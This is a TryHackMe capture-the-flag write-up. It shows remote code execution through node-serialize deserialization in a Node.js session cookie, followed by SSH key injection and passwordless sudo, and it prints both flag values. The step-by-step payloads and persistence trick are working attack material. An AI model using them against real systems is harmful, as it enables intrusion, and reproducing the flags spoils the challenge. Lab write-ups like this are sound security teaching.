---
tags:
  - CTF
  - TryHackMe
  - writeup
  - node-serialize
  - deserialization
  - rce
  - nodejs
  - ssh-key-injection
  - sudo-nopasswd
difficulty: Easy
platform: TryHackMe
date: 2026-04-11
status: Pwned ✅
flags:
  user: 0ba48780dee9f5677a4461f588af217c
  root: 2cd5a9fd3a0024bfa98d01d69241760e
---

# Jax sucks alot............. — TryHackMe

---

## Summary

Horror LLC is a Node.js web application with a newsletter signup form. The email parameter is stored in a base64-encoded session cookie using `node-serialize`, which is vulnerable to deserialization RCE via the `_$$ND_FUNC$$_` pattern. Initial shell as `ubuntu` was obtained by writing an SSH public key through `execSync`, and root was trivial via `sudo` with NOPASSWD ALL.

---

## Flags

| Flag | Value |
|------|-------|
| User flag | `0ba48780dee9f5677a4461f588af217c` |
| Root flag | `2cd5a9fd3a0024bfa98d01d69241760e` |

---

## Enumeration

Add target to `/etc/hosts`:

```bash
echo "<IP> horrorllc.thm" | sudo tee -a /etc/hosts
```

Nmap scan:

```bash
nmap -sV -sC -p- -Pn --min-rate 5000 <IP>
# Ports open: 22 (SSH OpenSSH 8.2p1), 80 (HTTP Node.js)
```

The web server on port 80 serves a single page titled "Horror LLC" with a newsletter signup form. Built with Node.js per the page subtitle.

```bash
# Directory brute-force returned nothing — all paths return the same 3559-byte page
feroxbuster -u http://horrorllc.thm/ -w /usr/share/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt
```

The signup form JavaScript takes the email input, appends it as a query parameter, and sends a POST request. Inspecting response headers on POST reveals the email is stored in a base64-encoded session cookie:

```bash
curl -s -D - -X POST "http://horrorllc.thm/?email=HEADERTEST" -o /dev/null
# Set-Cookie: session=eyJlbWFpbCI6IkhFQURFUlRFU1QifQ==; Max-Age=900000; HttpOnly, Secure
```

```bash
echo "eyJlbWFpbCI6IkhFQURFUlRFU1QifQ==" | base64 -d
# {"email":"HEADERTEST"}
```

Sending a GET request with the session cookie renders the stored email into the page:

```bash
curl -s -b "session=$(echo -n '{"email":"FINDME"}' | base64)" http://horrorllc.thm/ | grep "updated at"
# <h3>We'll keep you updated at: FINDME</h3>
```

> [!note] **Two-Step Render Pattern**
> The POST stores the value in the cookie. The GET renders it from the cookie. Testing injection payloads requires setting the cookie, then issuing a separate GET to see the result.

---

## Step 1 — SSTI Testing (Dead End)

SSTI payloads for Nunjucks, Handlebars, EJS, and Pug were tested. All rendered literally in the page output:

```bash
curl -s -b "session=$(echo -n '{"email":"{{7*7}}"}' | base64)" http://horrorllc.thm/ | grep "updated at"
# <h3>We'll keep you updated at: {{7*7}}</h3>
```

No template engine is processing the email value. The server is simply deserializing the JSON cookie and inserting the string into the HTML.

> [!warning] **Shell Eats Curly Braces**
> Raw `{{` in shell commands gets mangled by bash/zsh. Always URL-encode (`%7B%7B`) or use heredoc/file-based payloads to avoid silent corruption of your SSTI tests.

---

## Step 2 — Node.js Deserialization RCE via node-serialize

Node.js + JSON cookie storage suggests `node-serialize` deserialization. The `_$$ND_FUNC$$_` marker triggers function deserialization with an IIFE `()` for immediate execution.

```bash
cat > /tmp/payload.json << 'ENDOFPAYLOAD'
{"email":"_$$ND_FUNC$$_function(){return require('child_process').execSync('whoami').toString().trim()}()"}
ENDOFPAYLOAD
COOKIE=$(base64 -w0 /tmp/payload.json)
curl -s -b "session=$COOKIE" http://horrorllc.thm/ | grep "updated at"
# <h3>We'll keep you updated at: ubuntu</h3>
```

Confirmed: RCE as `ubuntu` (uid=1001).

```bash
# Verify with id command
cat > /tmp/payload.json << 'ENDOFPAYLOAD'
{"email":"_$$ND_FUNC$$_function(){return require('child_process').execSync('id').toString().trim()}()"}
ENDOFPAYLOAD
COOKIE=$(base64 -w0 /tmp/payload.json)
curl -s -b "session=$COOKIE" http://horrorllc.thm/ | grep "updated at"
# <h3>We'll keep you updated at: uid=1001(ubuntu) gid...</h3>
```

> [!tip] **Use execSync with Return for Output**
> `execSync` blocks and returns stdout. Using `exec` (async) returns `undefined` since the function completes before the command finishes. Always use `execSync` when you need to read output through the render point.

> [!warning] **Multi-Line Output Truncation**
> Commands producing multi-line output (like `ls -la`) cause the response to hang or truncate. Pipe through `base64 -w0` to flatten output, or stick to single-line commands.

---

## Step 3 — SSH Key Injection for Stable Shell

Reverse shell attempts failed due to network connectivity constraints. Instead, wrote an SSH public key to the target:

```bash
PUBKEY=$(cat ~/.ssh/id_rsa.pub)

cat > /tmp/payload.json << ENDOFPAYLOAD
{"email":"_\$\$ND_FUNC\$\$_function(){return require('child_process').execSync('mkdir -p /home/ubuntu/.ssh && echo \"$PUBKEY\" >> /home/ubuntu/.ssh/authorized_keys && echo DONE').toString().trim()}()"}
ENDOFPAYLOAD
COOKIE=$(base64 -w0 /tmp/payload.json)
curl -s -b "session=$COOKIE" http://horrorllc.thm/ | grep "updated at"
# <h3>We'll keep you updated at: DONE</h3>
```

```bash
ssh ubuntu@horrorllc.thm
# ubuntu@ip-10-146-164-250:~$
```

> [!important] **SSH Key Write as Shell Alternative**
> When reverse/bind shells fail due to firewall rules or network constraints, writing your public key to `~/.ssh/authorized_keys` gives a full interactive session through the already-open SSH port. Requires write access to the target user's home directory.

---

## Step 4 — User Flag

```bash
cat /home/dylan/user.txt
# 0ba48780dee9f5677a4461f588af217c
```

---

## Step 5 — Privilege Escalation via sudo NOPASSWD

```bash
sudo -l
# (ALL : ALL) ALL
# (ALL) NOPASSWD: ALL
```

```bash
sudo cat /root/root.txt
# 2cd5a9fd3a0024bfa98d01d69241760e
```

No privesc required. `ubuntu` has full passwordless sudo.

---

## Attack Chain Summary

```
Port 80 Node.js app → newsletter signup form
  → Email stored in base64 JSON session cookie
    → node-serialize deserialization (IIFE via _$$ND_FUNC$$_)
      → execSync RCE as ubuntu (uid=1001)
        → SSH public key written to authorized_keys
          → SSH as ubuntu → user flag in /home/dylan/user.txt
            → sudo NOPASSWD ALL → root flag
```

---

## Key Concepts

**Node.js Deserialization via node-serialize**

The `node-serialize` npm package deserializes JSON objects and can instantiate functions marked with the `_$$ND_FUNC$$_` prefix. When combined with an IIFE (Immediately Invoked Function Expression) denoted by trailing `()`, the function executes during deserialization. This is a well-known vulnerability (CVE-2017-5941) that grants RCE whenever user-controlled data flows into `unserialize()`. The fix is to never deserialize untrusted input, or to use `JSON.parse()` which does not support function types.

**Cookie-Based Deserialization Attacks**

Session cookies that store serialized objects are a common deserialization target. The attack pattern: intercept the cookie, decode it (often base64), inject a malicious serialized object, re-encode, and send it back. The server deserializes the cookie on the next request, executing the payload. This is distinct from SSTI because the vulnerability is in the deserialization layer, not the template engine.

**SSH Key Injection as Persistence**

When RCE is achieved but reverse/bind shells are blocked by firewall rules, writing an SSH public key to the target's `authorized_keys` file provides a stable, encrypted, interactive session through an already-open port. This technique requires the SSH service to be running and the compromised user to have a writable home directory. It is also a common persistence mechanism in real-world intrusions.

**execSync vs exec in Node.js Exploitation**

`child_process.execSync()` blocks execution and returns stdout as a Buffer, making it ideal for data exfiltration through render points. `child_process.exec()` is asynchronous and returns immediately, so the calling function gets `undefined` before the command completes. For deserialization payloads where output must flow back through the HTTP response, always use `execSync`.

---

## Dead Ends

| Approach | Why It Failed |
|----------|---------------|
| SSTI (Nunjucks, EJS, Pug, Handlebars) | Email value is inserted as a raw string, not processed by a template engine |
| Reverse shell (bash, mkfifo, Node.js native) | Target could not route back to attacker IP; firewall or NAT blocking outbound |
| Bind shell (nc -e) | nc on target did not support `-e` flag, connection refused |
| POST body delivery | Server reads email from query parameter only, ignores POST body |

---

## Bad habits this room catches

- Assuming `{{` payloads are being delivered correctly without checking for shell interpolation of curly braces
- Jumping straight to SSTI without checking response headers for serialization indicators (Set-Cookie with base64 JSON)
- Ignoring the distinction between `exec` and `execSync` when building Node.js payloads
- Not testing basic connectivity before spending time crafting reverse shell payloads

---

## Don't walk into this

- The signup form's client-side JS sets an intentionally expired cookie before the POST, which is a red herring. The real session cookie comes from the server response.
- Every path on the server returns 200 with the same page. Don't waste time brute-forcing directories; the attack surface is the cookie, not hidden endpoints.
- Multi-line command output through the deserialization render point will hang the request. Use `base64 -w0` to flatten or stick to single-line commands until you have a proper shell.

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning and service enumeration |
| `feroxbuster` | Directory brute-forcing |
| `curl` | Manual HTTP request crafting and cookie manipulation |
| `base64` | Encoding/decoding session cookies |
| `ssh` | Stable shell via key injection |

---

## Lessons Learned

1. **Check response headers early.** The `Set-Cookie` header with a base64 JSON payload immediately pointed to deserialization as the attack vector. Running `curl -D -` on the first interaction would have saved time spent on SSTI testing.

2. **Shell escaping breaks injection payloads silently.** Bash interprets `$$` as the current PID and `{{` can be mangled by brace expansion. Use heredocs with `'ENDOFPAYLOAD'` (single-quoted delimiter prevents expansion) or write payloads to files to avoid invisible corruption.

3. **Have an SSH key write in your back pocket.** When outbound connectivity is blocked and reverse shells fail, key injection through an already-open SSH port is a reliable fallback. This takes seconds and gives a full PTY.

4. **Deserialization and SSTI are different bugs with similar symptoms.** Both involve user input appearing in rendered output, but deserialization happens before template rendering. When SSTI payloads render literally, pivot to deserialization testing, especially with Node.js/Java/PHP backends.

---

*TryHackMe — Jax sucks alot............. | Pwned*
